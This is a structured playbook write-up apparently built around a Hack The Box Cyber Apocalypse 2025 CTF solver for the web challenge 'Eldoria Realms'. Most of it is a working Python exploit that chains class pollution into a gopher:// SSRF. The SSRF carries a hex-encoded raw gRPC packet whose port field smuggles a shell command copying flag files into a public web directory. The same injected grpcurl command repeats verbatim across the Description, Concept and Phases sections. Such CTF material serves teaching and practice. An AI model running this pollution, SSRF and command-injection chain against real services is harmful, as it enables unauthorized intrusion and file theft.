# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9C00AEB26B1FD140`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: web/web_eldoria_realms/htb/solver.py
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_eldoria_realms/htb/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

# sniffed using tcpdump https://bkubiak.github.io/grpc-raw-requests/ # grpcurl -plaintext -proto live_data.proto -d '{"ip": "127.0.0.1", "port": "1337; cp /flag* /app/eldoria_api/public/flag.txt"}' localhost:50051 live.LiveDataService/CheckHealth

## Concept

# sniffed using tcpdump https://bkubiak.github.io/grpc-raw-requests/ # grpcurl -plaintext -proto live_data.proto -d '{"ip": "127.0.0.1", "port": "1337; cp /flag* /app/eldoria_api/public/flag.txt"}' localhost:50051 live.LiveDataService/CheckHealth

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- web_exploitation

## Tools

tcpdump

## Phases

### analysis: Review the documented script

# sniffed using tcpdump https://bkubiak.github.io/grpc-raw-requests/ # grpcurl -plaintext -proto live_data.proto -d '{"ip": "127.0.0.1", "port": "1337; cp /flag* /app/eldoria_api/public/flag.txt"}' localhost:50051 live.LiveDataService/CheckHealth

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import requests

HOST, PORT = "127.0.0.1", 1337
CHALLENGE_URL = f"http://{HOST}:{PORT}"

def connect_ream(session):
	try:
		session.get(f"{CHALLENGE_URL}/connect-realm", timeout=2)
	except requests.exceptions.ReadTimeout:
		pass

def merge_fates(session):
	session.post(f"{CHALLENGE_URL}/merge-fates", json=class_pollution())

def class_pollution():
	payload = {
		"class": {
			"superclass": {
				"realm_url": grpc_packet()
			}
		}
	}
	return payload

def grpc_packet():
	# sniffed using tcpdump https://bkubiak.github.io/grpc-raw-requests/
	# grpcurl -plaintext -proto live_data.proto -d '{"ip": "127.0.0.1", "port": "1337; cp /flag* /app/eldoria_api/public/flag.txt"}' localhost:50051 live.LiveDataService/CheckHealth
	magic = "505249202a20485454502f322e300d0a0d0a534d0d0a0d0a"
	settings = "000000040100000000"
	headers = "00007c010400000001838645986283772af9cddcb7c691ee2d9dcc42b17a7293ae328e84cf418ba0e41d139d09b8d800d87f5f8b1d75d0620d263d4c4d65647aa59acac96d9431217bad1da6a2453faa8ea772d8831ea51054ff6a4d65645a63b015db75707f40027465864d833505b11f408e9acac8b0c842d6958b510f21aa9b839bd9ab"
	data = "000042000100000001000000003d0a093132372e302e302e311230313333373b206370202f666c61672a202f6170702f656c646f7269615f6170692f7075626c69632f666c61672e747874"

	packet = magic + settings + headers + data

	encoded_packet = ""
	for i in range(int(len(packet) / 2)):
		encoded_packet += "%" + packet[2*i:2*(i+1)]

	return f"gopher://127.0.0.1:50051/_{encoded_packet}"

def get_flag():
	flag = requests.get(f"{CHALLENGE_URL}/flag.txt").text
	return flag

def pwn():
	session = requests.Session()
	merge_fates(session)
	connect_ream(session)

	print(get_flag())

def main():
	pwn()

if __name__ == "__main__":
	main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `web/web_eldoria_realms/htb/solver.py`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_eldoria_realms/htb/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
